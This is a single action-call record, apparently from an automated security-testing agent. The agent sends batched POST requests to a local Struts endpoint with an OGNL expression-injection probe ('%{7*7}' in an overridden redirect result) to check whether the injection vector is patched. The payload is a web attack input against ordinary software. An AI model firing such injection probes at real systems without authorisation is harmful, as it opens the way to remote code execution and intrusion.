# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~10s, look for 500 stack traces or OGNL evaluation in response; if all return normal 200/404, vector is patched","directly_call_identifier":"struts_result_override_and_error_trigger","directly_call_tool_name":"batch_do_http_request","directly_call_tool_params":{"base-url":"http://127.0.0.1:32806","body":"message=test\u0026__result=redirect\u0026location=%25%7B7*7%7D","concurrent":3,"https":"no","max-body-size":4096,"method":"POST","paths":"/sendMessageAction.action\n/sendMessageAction.action\n/sendMessageAction.action","timeout":10}}
```

